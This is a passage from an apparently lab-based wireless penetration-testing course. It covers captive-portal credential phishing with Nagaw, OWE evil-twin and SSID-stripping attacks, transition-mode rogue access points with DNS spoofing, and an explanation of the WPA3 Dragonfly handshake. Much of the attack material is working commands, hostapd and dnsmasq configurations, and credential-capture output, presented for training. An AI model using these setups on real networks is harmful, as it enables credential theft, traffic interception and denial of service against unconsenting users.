Next, we'll launch [Nagaw](https://github.com/bransh/Nagaw), a tool designed to automate captive portal attacks. By using the command below, we can block client internet access on `wlan1`, serve a fake login page, and then route traffic through `wlan2` after credentials are captured. This helps disguise the attack by maintaining the illusion of a functional network.

```shell
python2 nagaw.py -i wlan1 -o wlan2 -t demo

[*] Starting at 2024-08-28 12:53 ...
[*] Starting dnsmasq ...
[*] Cleaning iptables rules from the system ...
[*] Configuring NAT for providing Internet via wlan2 ...
[*] Configuring iptables for redirecting HTTP(s) to this host ...
[*] Loading phishing scenarios from /opt/Nagaw/template-pages ...
[*] Selecting "Victim Company WiFi Login Page" template ...
[*] Starting HTTP/HTTPS server at ports 80/443 ...


```

Once active, Nagaw presents clients with a fake login portal any time they attempt to browse the internet.


![Login page for a secured wireless portal. URL: 10.0.0.1, marked "Not secure." Fields for Domain\Username and Password. Button labeled "Log In." For Sample Company's employees only.](images/module-304-011.jpg)


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> We did not configure DNS, DHCP, or IP forwarding manually, since <b>Nagaw</b> handles these by default.
</div>
<br>

When credentials are submitted, Nagaw logs them to the terminal and restores internet access for the victim.

```shell
python2 nagaw.py -i wlan1 -o wlan2 -t demo

[*] Starting at 2025-09-06 05:55 ...
[*] Starting dnsmasq ...
[*] Cleaning iptables rules from the system ...
[*] Configuring NAT for providing Internet via wlan2 ...
[*] Configuring iptables for redirecting HTTP(s) to this host ...
[*] Loading phishing scenarios from /opt/Nagaw/template-pages ...
[*] Selecting "Victim Company WiFi Login Page" template ...
[*] Starting HTTP/HTTPS server at ports 80/443 ...
[+] New Credentials obtained from 10.0.0.24 :
    -> {u'username': u'<snip>', u'password': u'<snip>'}
[*] Providing internet access to 10.0.0.24 ...
[+] New victim(s):
    MAC: 32:96:11:9e:54:0a / IP: 10.0.0.24
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> For demonstration purposes in the lab, we used Nagaw's default captive portal template by specifying `-t demo`. However, in real-world scenarios, it's advisable to customize the captive portal to make it appear more familiar and authentic to the target.
</div>
<br>


# OWE Collider Evil Twin Attack

---

Suppose we want to create a denial-of-service (DoS) condition against an OWE network. One approach is to introduce a rogue access point using a mismatched protocol such as WPA2. By configuring a fake AP with the `same SSID and BSSID` as the target but using `WPA2-PSK` instead of OWE, we can disrupt the normal authentication process. This mismatch can cause client devices to fail their connection attempts, as the network appears to support both protocols simultaneously. This tactic is commonly referred to as a `collider evil twin` attack.

We can exploit this behavior by deploying a second rogue AP configured for `OWE`, but using a different BSSID. With the real AP effectively blocked and the WPA2 rogue causing connection failures, users may manually connect to the OWE rogue AP instead. In this scenario, [SSID stripping](https://aireye.tech/2021/09/13/the-ssid-stripping-vulnerability-when-you-dont-see-what-you-get/) can be used to make the rogue AP appear identical to the legitimate one in the network list, boosting the deception even further.

To implement this setup, two wireless interfaces are required.

- `wlan0` → `WPA2 Evil Twin (identical BSSID)`
- `wlan1` → `OWE Evil Twin (separate BSSID)`

---

### Enumeration

For this example, let's imagine we ran Airodump-ng and came across the following.

```shell
airodump-ng wlan0mon -w WPA

 CH  1 ][ Elapsed: 24 s ][ 2025-08-23 23:47 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH 
                                         
 D4:41:3D:EB:29:D5  -28   0       19        0    0   4   54   WPA3 CCMP   OWE  HackMe

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Pro

 D4:41:3D:EB:29:D5  32:96:11:9e:54:0a  -29    0 -11      0        6
```

Based on the output, we would note several key details.

- `BSSID`: D4:41:3D:EB:29:D5
- `SSID`: HackMe
- `Operating Channel`: 4
- `Authentication type`: OWE

The AP in question is using OWE and is therefore a suitable target. Thus, we can move on to configuring our rogue access points.

---

### Performing the Attack

The first step is to create and configure the hostapd configuration file (`hostapd-wpa2.conf`) for WPA2 auth. Since this file defines the parameters for our rogue AP, we can use the information gathered from the enumeration phase to make it closely mimic the legitimate AP. Below is an example of such a configuration.

```config
interface=wlan1
ssid=HackMe
hw_mode=g
bssid=D4:41:3D:EB:29:D5
channel=1
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=ThiswillcauseissuesIamsureofit
```

The key parameters in the above configuration file include:

- `SSID`: Set to match the target AP
- `BSSID`: Set to match the target AP
- `Channel`: Set to match the target AP
- `Authentication`: WPA2-PSK (wpa_key_mgmt=WPA-PSK)
- `WPA Password`: Set to a password we decide (wpa_passphrase=ThiswillcauseissuesIamsureofit)

Once the config has been saved, we can start the rogue WPA2 access point that creates the protocol mismatch.

```shell
sudo hostapd hostapd-wpa2.conf

wlan0: interface state UNINITIALIZED->ENABLED
wlan0: AP-ENABLED 
wlan0: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
wlan0: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
wlan0: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
wlan0: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
```

The presence of our mismatched AP creates a denial-of-service for client devices, causing highly unstable connectivity. From an end user's perspective, this can be extremely disruptive and frustrating, as they are unable to maintain a reliable connection.

In order to capitalize on this, we'll create another rogue AP using OWE, using an SSID closely resembling that of the target AP. By leveraging the `SSID Stripping` technique, the rogue AP will appear identical to the legitimate AP in the GUI, while in reality, it is broadcasting a different SSID. This slight discrepancy ensures that the rogue AP shows up differently in the device's 'Available Networks' list compared to the genuine network name.

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> The SSID Stripping vulnerability affects all major software platforms, including Microsoft Windows, Apple iOS/macOS, Android, and Ubuntu.
</div>
<br>

AirEye's research team [discovered](https://aireye.tech/2021/09/13/the-ssid-stripping-vulnerability-when-you-dont-see-what-you-get/) that many special characters, particularly those categorized as non-printable `UTF-8` characters, are omitted when the network names (ESSIDs) are displayed. These kinds of display errors can be exploited to bypass security settings implemented on certain Wi-Fi clients, such as those in Microsoft systems.

#### Types of Display Errors
- `Type 1 Errors - Display Prefix`: The displayed SSID only shows a prefix of the full network name, hiding the appended malicious elements.
- `Type 2 Errors - Character Omission`: Non-printable or special characters are omitted from the displayed SSID, leading to discrepancies between the actual and displayed network names.
- `Type 3 Errors - Display Overflow`: Long SSIDs can cause the display to truncate or overflow, concealing critical parts of the name that might alert users.

In this attack, the name of the AP appears identical to the legitimate network name for the user. However, Windows processes the full name (including the non-printable characters) and identifies it as a new network. As a result, when the client attempts to connect, it treats the AP as an unfamiliar network and prompts the user to enter sensitive info like their username, password and other authentication details; similar to how it handles first-time connections. This behavior creates an opportunity for attackers to capture credentials during the login process.

Following are the characters that can be used for this attack to create an AP.

| Character | Working | Description |
| ----------- | ----------- | ----------- |
| `\x20` | ✔ | Add a space, like a white space after ESSID |
| `\x00` | ✔ | For NULL after ESSID, it'll omit all characters after it  |
| `\t` | ✔ | Add tab after ESSID |
| `\r` | ✔ | Add new line after ESSID |
| `\n` | ✔ | For a enter, similar to '\r' after ESSID |


When attacking a `Linux` environment, special characters such as `\t` (tab), `\x00` (null), and `\x20` (space) can be used in the rogue AP's SSID to make it appear identical to the legitimate AP in the user interface. These characters are either displayed as spaces or omitted entirely.

![Wi-Fi network menu showing two "HackMe" networks under wlan0, status disconnected. Icons indicate available networks.](images/module-304-013.png)


While `\n` (newline) and `\r` (carriage return) add a visible new line at the end of the SSID, they are not recommended for use in attacks targeting Linux clients. The visible line break can appear suspicious to users, reducing the likelihood of successfully deceiving them.

![Wi-Fi network menu showing "HackMe" networks under wlan0 and wlan1, both disconnected. Icons indicate available networks.](images/module-304-012.png)


In our case, we'll set the SSID stripping option to `\t`, which will create a rogue AP with an extra space at the end of the name. Alternatively, we can use `\x00` or `\x20` to create a rogue AP that appears similar in the UI. Now that we've decided on the special character to use, let's save the OWE hostapd configuration file as `hostapd-owe.conf`

```config
interface=wlan2
ssid2=P"HackMe\t"
utf8_ssid=1
channel=1
ieee80211w=2
bssid=62:ac:c0:56:0a:66
wpa=2
wpa_key_mgmt=OWE
rsn_pairwise=CCMP
```

In the configuration above, we modified the BSSID to be different from the target AP and set `ssid2=P"HackMe\t"`, as the `ssid2` option supports [alternative SSID formats](https://android.googlesource.com/platform/external/wpa_supplicant_8/+/master/hostapd/hostapd.conf#90). Here, it's defined using a printf-style escaped string. For example, `\t` represents a tab character. The accepted formats include:

- A double-quoted string (`"TestSSID"`)
- A hex dump (`73696d706c655f73736964` → `"simple_ssid"`)
- A printf-escaped string (`P"HackMe\t"`)

The `utf8_ssid=1` setting tells Hostapd to interpret the SSID as UTF-8. This allows special or non-ASCII characters (such as tabs, emojis, spaces, or accented letters) to be displayed properly on client devices.

After saving the configuration, we can launch the OWE rogue AP.

```shell
sudo hostapd hostapd-owe.conf

sudo hostapd owe.conf
wlan2: interface state UNINITIALIZED->ENABLED
wlan2: AP-ENABLED 
wlan2: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
wlan2: STA 32:96:11:9e:54:0a IEEE 802.11: associated (aid 1)
wlan2: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
wlan2: STA 32:96:11:9e:54:0a IEEE 802.11: associated (aid 1)
wlan2: STA 32:96:11:9e:54:0a IEEE 802.11: authenticated
wlan2: STA 32:96:11:9e:54:0a IEEE 802.11: associated (aid 1)
wlan2: AP-STA-CONNECTED 32:96:11:9e:54:0a
wlan2: STA 32:96:11:9e:54:0a RADIUS: starting accounting session 300BADFC20A91412
wlan2: STA 32:96:11:9e:54:0a WPA: pairwise key handshake completed (RSN)
wlan2: EAPOL-4WAY-HS-COMPLETED 32:96:11:9e:54:0a
```

![Wi-Fi network menu showing two "HackMe" networks under wlan0, status disconnected. Icons indicate available networks.](images/module-304-014.png)

Once a client connects to our rogue access point, we can shift to an MITM attack. One common technique, which we used in the previous section, is to deploy a captive portal and phish for credentials. In this case, we'll once again use [Nagaw](https://github.com/bransh/Nagaw) to spin up a captive portal. 

```shell
python2 nagaw.py -i wlan2 -o wlan3 -t demo

[*] Starting at 2024-08-28 12:53 ...
[*] Starting dnsmasq ...
[*] Cleaning iptables rules from the system ...
[*] Configuring NAT for providing Internet via wlan2 ...
[*] Configuring iptables for redirecting HTTP(s) to this host ...
[*] Loading phishing scenarios from /opt/Nagaw/template-pages ...
[*] Selecting "Victim Company WiFi Login Page" template ...
[*] Starting HTTP/HTTPS server at ports 80/443 ...
```

After the Nagaw server launches, it will host a fake captive portal. Clients attempting to access the internet will be redirected to a login page, as shown below.

![Login page for a secured wireless portal. URL: 10.0.0.1, marked "Not secure." Fields for Domain\Username and Password. Button labeled "Log In." For Sample Company's employees only.](images/module-304-015.jpg)


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> We did not configure DNS, DHCP, or IP forwarding manually, since <b>Nagaw</b> handles these by default.
</div>
<br>

When a client successfully submits their credentials, they will be printed to the Nagaw server's terminal output.

```shell
python2 nagaw.py -i wlan1 -o wlan2 -t demo

[*] Starting at 2024-08-28 12:53 ...
[*] Starting dnsmasq ...
[*] Cleaning iptables rules from the system ...
[*] Configuring NAT for providing Internet via wlan2 ...
[*] Configuring iptables for redirecting HTTP(s) to this host ...
[*] Loading phishing scenarios from /opt/Nagaw/template-pages ...
[*] Selecting "Victim Company WiFi Login Page" template ...
[*] Starting HTTP/HTTPS server at ports 80/443 ...
[+] New victim(s):
    MAC: 32:96:11:9e:54:0a / IP: 10.0.0.36
[+] GET request from 10.0.0.36 for http://captive.apple.com/hotspot-detect.html
[+] GET request from 10.0.0.36 for http://captive.apple.com/hotspot-detect.html
[+] GET request from 10.0.0.36 for http://captive.apple.com/fonts/glyphicons-halflings-regular.woff
[+] GET request from 10.0.0.36 for http://captive.apple.com/fonts/glyphicons-halflings-regular.ttf
[+] GET request from 10.0.0.36 for http://captive.apple.com/fonts/glyphicons-halflings-regular.svg
[+] GET request from 10.0.0.36 for http://captive.apple.com/hotspot-detect.html
[D] POST request from 10.0.0.36 for http://captive.apple.com/login
[+] New Credentials obtained from 10.0.0.36 :
    -> {u'username': u'<snip>', u'password': u'<snip>'}
[*] Providing internet access to 10.0.0.36 ...
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> For demonstration purposes in the lab, we used Nagaw's default captive portal template by specifying `-t demo`. However, in real-world scenarios, it is advisable to customize the captive portal to make it appear more familiar and authentic to the target.
</div>
<br>


# OWE Transition Mode Evil Twin

---

In previous sections, we mentioned how some OWE networks operate in [Transition Mode](https://www.wi-fi.org/system/files/Wi-Fi%20Enhanced%20Open%20specification%20v1.2.pdf#page=6) as a way to enable encrypted and unencrypted sessions simultaneously. Under this configuration, the AP broadcasts both an Open and an OWE-encrypted BSSID under the same SSID, with each beacon including an `OWE Transition Mode` element that points to its companion BSSID. 

By analyzing beacon frames, we can determine whether a target is running in transition mode and decide on a suitable strategy: either attack a truly open network directly or attempt a downgrade by cloning the open BSSID as an evil twin. Using [MANA-style](https://github.com/sensepost/hostapd-mana/wiki/KARMA---MANA-Attack-Theory) beacon flooding or deauthentication, we can steer clients away from the OWE BSSID and entice them to connect to our rogue AP. In this section, we will walk through how to build such an access point and leverage the OWE Transition Mode element to appear legitimate to client devices.


---

### Enumeration

In the GUI, the Wi-Fi network `HTB-Open` appears with a lock icon, signifying encryption is enabled.

![Wi-Fi network menu showing "HTB-Open" network, status disconnected. Options for connecting to hidden networks, VPN connections, enabling networking and Wi-Fi, and editing connections.](images/module-304-016.png)

To confirm whether it's running in transition mode, we need to capture and inspect its beacon frames. But first, the `wlan1` interface will be set to monitor mode.

```shell
sudo airmon-ng start wlan1

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    559 NetworkManager
    798 wpa_supplicant

PHY     Interface       Driver          Chipset

phy0    wlan0           rt2800usb       Ralink Technology, Corp. RT2870/RT3070
                (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
                (mac80211 station mode vif disabled for [phy0]wlan0)
```

Subsequently, we perform the typical Airodump-ng scan while saving the results to a capture file.

```shell
airodump-ng wlan1mon -c 1 -w HTB

 CH  1 ][ Elapsed: 18 s ][ 2025-09-20 13:35 ][

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 FE:E1:DE:CE:A5:ED  -28 100       31        0    0   1   54   OPN              HTB-Open                          
 D8:D6:3D:EB:29:D5  -47 100       32        0    0   1   54   WPA3 CCMP   OWE  <length:  0>                      

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 D8:D6:3D:EB:29:D5  CA:46:BC:E7:47:7D  -29    0 - 1      0       11
```

The results of our scan shows the `HTB-Open` access point operating with Open authentication, while a hidden SSID on the same channel is using OWE. The two access points together, broadcasting side-by-side, is a telltale indicator of transition mode. We also observe a client device connected to the hidden SSID, so we can conclude that the client supports OWE. 

Let's now take a look at the capture file generated by Airodump-ng (`HTB-01.cap`). Open it with Wireshark and apply the following filter:

`wlan.fc.type_subtype == 8`

This filter will isolate and display only the beacon frames. As we mentioned earlier, by inspecting the beacon frames contain the information we're looking for regarding the network's capabilities.

![Wireshark capture filter: WLAN frame subtype 8. Entries: No. 1 and 2. Sources: d8:d6:3d:eb:29:d5, fe:e1:de:ce:a5:ed. Destination: Broadcast. Protocol: 802.11. Info: Beacon frames, SSIDs Wildcard (Broadcast) and HTB-Open.](images/module-304-019.png)

Within the beacon frame for HTB-Open, under `Tagged Parameters` → `Vendor Specific`, we find the `OWE Transition Mode` information element. This confirms transition mode is enabled and reveals the BSSID and SSID of the hidden OWE access point.

![Wireshark capture filter: WLAN frame subtype 8. Entries: No. 1 and 2. Sources: d8:d6:3d:eb:29:d5, fe:e1:de:ce:a5:ed. Destination: Broadcast. Protocol: 802.11. Info: Beacon frames, SSIDs Wildcard (Broadcast) and HTB-Open. Tagged parameters: SSID HTB-Open, OWE Transition Mode, SSID HTB-OWE.](images/module-304-018.png)

Next, we can inspect the beacon frame for the wildcard SSID (the hidden SSID advertising OWE support). This frame also includes the `OWE Transition Mode` field, confirming the two networks are paired via transition mode.

![Wireshark capture filter: WLAN frame subtype 8. Entries: No. 1 and 2. Sources: d8:d6:3d:eb:29:d5, fe:e1:de:ce:a5:ed. Destination: Broadcast. Protocol: 802.11. Info: Beacon frames, SSIDs Wildcard (Broadcast) and HTB-Open. Tagged parameters: Wildcard SSID, Opportunistic Wireless Encryption, OWE Transition Mode.](images/module-304-017.png)

The `Vendor Specific` element is central to how OWE transition mode functions. When a device attempts to connect, it first sends a probe request to the open ESSID (e.g., `HTB-Open`). Devices that support OWE check the probe responses and beacon frames for the transition mode element. If found, the device will send a probe request for the hidden SSID (e.g., `HTB-OWE`) to establish a secure connection using OWE. For devices that don't support OWE, they simply connect to the open network as usual.


---

### Performing the Attack

For this attack, we'll set up a rogue AP that mimics both the Open and OWE networks. We'll also advertise the same OWE Transition Mode fields seen in the original beacon frames.

```config
interface=wlan0
ssid=HTB-OWE
bssid=d8:d6:3d:eb:29:d5
channel=1
hw_mode=g
country_code=US
ignore_broadcast_ssid=1
ieee80211w=1
wpa=2
wpa_key_mgmt=OWE
rsn_pairwise=CCMP
owe_transition_ssid="HTB-Open"
owe_transition_bssid=fe:e1:de:ce:a5:ed

bss=wlan0_0
ssid=HTB-Open
bssid=fe:e1:de:ce:a5:ed
owe_transition_ssid="HTB-OWE"
owe_transition_bssid=d8:d6:3d:eb:29:d5
```

This configuration file sets up two APs on the same wireless interface: one operating as an open network and the other with OWE support. The `owe_transition_ssid` and `owe_transition_bssid` parameters are used to link the two APs together and are required for transition-mode functionality. For a complete explanation, see the table below.

| Item | Description |
| ----------- | ----------- |
| `SSID` | Sets the Service Set Identifier (network name) of the OWE-enabled access point. |
| `BSSID` | Defines the MAC address of the AP. This is important for uniquely identifying the AP. |
| `Interface` | Specifies the wireless interface that hostapd will use to broadcast the AP. |
| `Channel` | Configures the wireless channel on which the AP will operate. |
| `hw_mode` | Sets the hardware mode to 802.11g (2.4 GHz Wi-Fi). |
| `country_code` | Sets regulatory domain compliance for the AP (frequency ranges, power limits) based on country regulations. |
| `ignore_broadcast_ssid` | Hides the SSID of the AP so it is not visible in normal network scans (hidden network). |
| `wpa_key_mgmt` |  Configures the AP to use Opportunistic Wireless Encryption (OWE) for unauthenticated encryption. |
| `rsn_pairwise` | Specifies the encryption cipher (CCMP/AES) used for securing communications. |
| `ieee80211w` | Enables Management Frame Protection (MFP) to protect certain management frames (optional for OWE). |
| `owe_transition_ssid` | Defines the SSID of the companion open AP to support OWE Transition Mode. Devices that do not support OWE will connect here instead. |
| `owe_transition_bssid` | Defines the BSSID of the open AP for transition-mode mapping. This links the hidden OWE AP and the open AP together for clients supporting transition mode. |
| `bss` | Defines a second BSS using the same physical interface. |


---

The second step is to configure routing for the evil twin, specifically DNS and DHCP servers for the fake access point. These services will assign IP addresses to connected clients and handle the routing of their requests. If we can provide seamless connectivity, we are more likely to mimic the legitimate access point.

To configure the routing correctly, we must:

- `Set up DNS and DHCP for the fake network`: Configure DNS and DHCP services for the rogue access point, so that clients receive valid IP addresses and can resolve domain names.
- `Assign a valid IP address to the wireless interface`: Configure the wireless interface hosting the fake access point with a proper IP address.
- `Modify the MAC address of the wireless interface`: Change the MAC address of interface to closely resemble that of the target access point. Fortunately, hostapd should handle this for us.

The DNS and DHCP services will use the same interface as the rogue AP.

```config
interface=wlan0
dhcp-range=10.0.0.100,10.0.0.254,255.255.255.0,24h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
server=8.8.8.8
server=8.8.4.4
listen-address=127.0.0.1
address=/#/10.0.0.1
log-dhcp
log-queries
```

After saving the above config file, we can launch the server with `dnsmasq`.

```shell
sudo dnsmasq -C dnsmasq.conf -d

dnsmasq: started, version 2.90 cachesize 150
dnsmasq: compile time options: IPv6 GNU-getopt DBus no-UBus i18n IDN2 DHCP DHCPv6 no-Lua TFTP conntrack ipset no-nftset auth cryptohash DNSSEC loop-detect inotify dumpfile
dnsmasq-dhcp: DHCP, IP range 10.0.0.100 -- 10.0.0.254, lease time 1d
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: reading /etc/resolv.conf
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 1.1.1.1#53
```

Next, we configure a valid IP address for the interface that will host the evil twin.  

```shell
sudo ifconfig wlan0 10.0.0.1/24
ifconfig wlan0

wlan0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 10.0.0.1  netmask 255.255.255.0  broadcast 10.0.0.255
        ether 02:00:00:00:03:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```


Additionally, we need to ensure that IP forwarding is enabled our attack host. Otherwise, we won't be able to route traffic between the rogue AP and the internet.

```shell
echo 1 > /proc/sys/net/ipv4/ip_forward
```

We also would prefer the victim, upon connecting to our rogue AP, is always redirected to our fake captive portal. For this, we can use `dnsspoof`.

```shell
sudo dnsspoof -i wlan0 

dnsspoof: listening on wlan0 [udp dst port 53 and not src 10.0.0.1]
```

Finally, we can launch the rogue access point using hostapd.

```shell
sudo hostapd open.conf

Configuration file: open.conf
wlan0: interface state UNINITIALIZED->COUNTRY_UPDATE
Using interface wlan0 with hwaddr d8:d6:3d:eb:29:d5 and ssid "HTB-OWE"
Using interface wlan0_0 with hwaddr fe:e1:de:ce:a5:ed and ssid "HTB-Open"
wlan0: interface state COUNTRY_UPDATE->ENABLED
wlan0: AP-ENABLED 
```

Now, whenever a client device connects or associates with our rogue AP, we have the opportunity for MITM. For demonstration purposes of this section, we'll use `tcpdump` to capture traffic and observe unencrypted messages sent by the client.


```shell
sudo tcpdump -i wlan0 -w HTB.cap

tcpdump: listening on wlan0, link-type EN10MB (Ethernet), snapshot length 262144 bytes
```

Within this capture, HTTP POST requests containing credentials may be observed.

![Network packet capture showing ICMP, DHCP, ARP, TCP, and HTTP protocols. Key entry: HTTP POST to /received.php with form data including "password" and "submit" as "Sign In."](images/module-304-020.png)


# SAE Overview

---

[Simultaneous Authentication of Equals (SAE)](https://en.wikipedia.org/wiki/Simultaneous_Authentication_of_Equals) is the authentication and key exchange mechanism introduced with WPA3 to replace the `Pre-Shared Key (PSK)` method used in WPA2. It provides stronger protection for Wi-Fi networks, especially against offline dictionary/brute-force attacks. Instead of directly relying on the shared password, SAE uses a password-authenticated key exchange (PAKE) protocol. Each side proves knowledge of the password without actually transmitting it, preventing attackers from capturing handshake data and attempting offline cracking. Even if a weak password is used, attackers can only test one guess per live authentication attempt, which drastically slows down brute-forcing.

---

## WPA3-Personal Modes

A WPA3-personal network can operate in two modes:

1. `WPA3-SAE (Solo Mode)`: Only WPA3-capable clients are allowed to connect. This enforces the Simultaneous Authentication of Equals (SAE) handshake (also known as the Dragonfly handshake) with mandatory Protected Management Frames (PMF), offering stronger security.
2. `WPA2/WPA3 Transition Mode`: Allows both WPA2-PSK and WPA3-SAE clients to connect. While this ensures compatibility with legacy devices, it weakens overall security since PMF can be set to optional, making the network susceptible to downgrade and transition attacks.


---

## The DragonFly Handshake

As a whole, the Dragonfly handshake used in WPA3-SAE may look quite similar to the WPA2 4-Way Handshake, but the underlying derivation process is significantly different. These changes introduce built-in resiliency against offline dictionary and brute-force attacks.

![Flowchart of Client and AP communication: Authentication (SAE Commit and Confirm), PMK derived, Association Request and Response, M1-M4 WPA Handshake. Both derive PTK; AP derives GTK and IGTK.](images/module-304-024.png)

The WPA3-SAE handshake can be broken down into two distinct phases:

1. `Simultaneous Authentication of Equals (SAE)`: Establishes mutual authentication between client and AP, deriving the Pairwise Master Key (PMK).
2. `EAPOL Message Exchange (4-Way Handshake)`: Uses the PMK to generate session keys and establish a secure communication channel.

The critical distinction here is that the PMK is derived during the SAE process itself, rather than being tied directly to a pre-shared key as in WPA2-PSK. This makes WPA3-SAE more robust against offline credential attacks. Because of this, it’s important to take a deeper look at SAE to understand how it achieves this resiliency.

---

### 1. Simultaneous Authentication of Equals

The Simultaneous Authentication of Equals (SAE) process can be summarized as follows:

![Flowchart of Client and Access Point communication: SAE Commit (Client and AP Scalar and New Point Sent), SAE Confirm (Shared Secret). Both verify, calculate shared secret, and derive PMK. WPA Handshake commences with new PMK.](images/module-304-023.png)

During SAE, the client and access point exchange two authentication phases:

1. SAE Commit Phase
2. SAE Confirm Phase

SAE is built on elliptic-curve cryptography (ECC), which incorporates multiple random values throughout the derivation process. These random elements make it extremely difficult to crack a captured WPA3 handshake. This is because many of the secrets used to generate the Pairwise Master Key (PMK) are computed offline and are never directly exposed in the handshake itself.

During the initial commit phase of PMK, both the client and the access point calculate four values:

- The client's scalar
- The client's new point
- The AP's scalar
- The AP's new point

These values are derived from a hashed password, which is computed as: 

`base_hashed_password = HMAC(max(AP_MAC, Client_MAC) | min(AP_MAC, Client_MAC) | PSK | counter)`

Here, the maximum and minimum of the MAC addresses are concatenated in order, combined with the pre-shared key (PSK), and a counter is added to generate the base hash.

From this base value, points are selected on the elliptic curve using a Key Derivation Function (KDF). The first step is to calculate the x-coordinate:

`x = ((KDF(base_hashed_password, len)) mod (p-1)) + 1`

Here, **p** refers to the prime field used by the Diffie-Hellman group (either MODP or ECP depending on implementation). This ensures the x-coordinate is mapped into the correct finite field size. This iterative process of generating valid points is known as hunting-and-pecking.

Next, the corresponding y-coordinate is calculated using the elliptic curve function:

`y = sqrt(E(x))`

Where **E(x)** is the elliptic curve equation evaluated at **x**. The result is the valid y-coordinate, which together with x defines the point:

`P = (x, y)`

This plotted point essentially represents the transformed hashed password on the elliptic curve, and forms the basis for the scalar and element values exchanged in the commit phase.

At this stage, both the access point (AP) and client are ready to begin the SAE Commit phase. In this step, each side selects two random values:

- A private value (denoted as `PrA` for the client and `PrB` for the AP)
- A mask value (denoted as `MA` for the client and `MB` for the AP)

Using these, they calculate their respective scalar values:

- `Client`: ClScalar = (PrA + MA) mod q
- `AP`:     APScalar = (PrB + MB) mod q

Here, **q** refers to the scalar field used by SAE.

Next, both the client and the AP calculate their new points using the pre-computed elliptic curve point p = (x, y) derived from the base_hashed_password:

- `Client`: ClNp = -MA * p
- `AP`:     APNp = -MB * p

These computed values (the scalar and the new point) are then exchanged between the AP and the client via an SAE Commit frame. Once received, each party validates the values to ensure they are legitimate before proceeding to the SAE Confirm phase.

Once the client and access point (AP) exchange their scalar and new point values, each side verifies the received data by recomputing a temporary value.

For the client, the calculation is:

`temp = PrA * (APScalar * p + APNp) = PrA * PrB * p`

For the AP, the calculation is:

`temp = PrB * (ClScalar * p + ClNp) = PrB * PrA * p`

Notice that in both cases, the result is equivalent (PrA * PrB * p), ensuring both parties compute the same shared secret.

Next, both the client and AP feed this temporary value into the elliptic-curve function E to derive the session key:

`k = E(temp)`

This process ensures that only devices knowing the correct password and performing the SAE commit correctly can derive the same k, which is then used to establish the Pairwise Master Key (PMK) for the WPA3 handshake.

After computing and verifying the temporary values, both the client and access point (AP) derive their shared keys, often referred to as tokens.

For the client, the token is calculated as:

`token = Hash(k | ClScalar | APScalar | ClNp | E(APNp) | AP_MAC)`

For the AP, the token is derived with a slightly different ordering:

`token = Hash(k | APScalar | ClScalar | APNp | E(ClNp) | Client_MAC)`

These tokens are exchanged in the SAE Confirm frames, allowing both sides to verify that the peer has computed the same shared secret k and is in possession of the correct password.

Finally, both the client and AP use these values to compute the Pairwise Master Key (PMK):

`PMK = HMAC(k, token)`

At this point, both parties have successfully derived the same PMK. The protocol then transitions into the standard 4-Way Handshake, which is responsible for generating the session keys (PTK and GTK).

The crucial distinction between WPA2 and WPA3 lies here: while WPA2 derives the PMK directly from the pre-shared key (PSK), WPA3's SAE handshake involves elliptic-curve computations and random values, making offline brute-force or dictionary attacks significantly more difficult.

---

### 2. EAPOL Message Exchange

During the 4-Way Handshake, the PMK derived from the SAE authentication process is used as the foundation for generating session keys. Unlike WPA2, there are virtually no direct indicators of the password after this derivation. This means that even if an attacker captures the Dragonfly handshake, the probability of recovering the PSK through offline brute-force or dictionary attacks is extremely low.

![Flowchart of Client and Access Point communication: Anonce sent from AP, Snonce and MIC sent by client, GTK, IGTK, and MIC sent over, Client acknowledges reception of GTK and IGTK.](images/module-304-022.png)

This resiliency comes from the inclusion of both the AP and client identities (`AP_MAC` and `Client_MAC`), along with random values that ensure each session produces a unique PMK. In other words, every new connection requires fresh computations, eliminating the possibility of reusing handshake material for offline cracking attempts.

However, WPA3's design is not without weaknesses. The SAE handshake is computationally expensive for both clients and access points. As a result, attackers may still exploit this by repeatedly forcing re-authentication, potentially overloading the AP and causing it to crash or enter a denial-of-service condition.


---

### The DragonFly Handshake Wireshark

Suppose we open a capture file containing a WPA3 handshake. We would typically observe the following sequence:

- `Initial SAE Commit (Authentication)`
- `Secondary SAE Confirm (Authentication)`
- `The WPA 4-Way Handshake`

![Network packet capture showing 802.11 and EAPOL protocols. Entries: Authentication and Association Request/Response between 96:2d:08 and Unionman_4d:e6:f1. SSID: HTB-Secure. EAPOL Key Messages 1 to 4 of 4.](images/module-304-021.png)

Together, these components form what is known as the Dragonfly handshake.

---

## Moving On

In the next section, we will focus on reconnaissance techniques for WPA3 networks, what to look for during analysis, and how certain misconfigurations can be exploited to recover passwords using downgrade attacks, brute-force methods, or evil twin tactics.


# SAE Reconnaissance

---

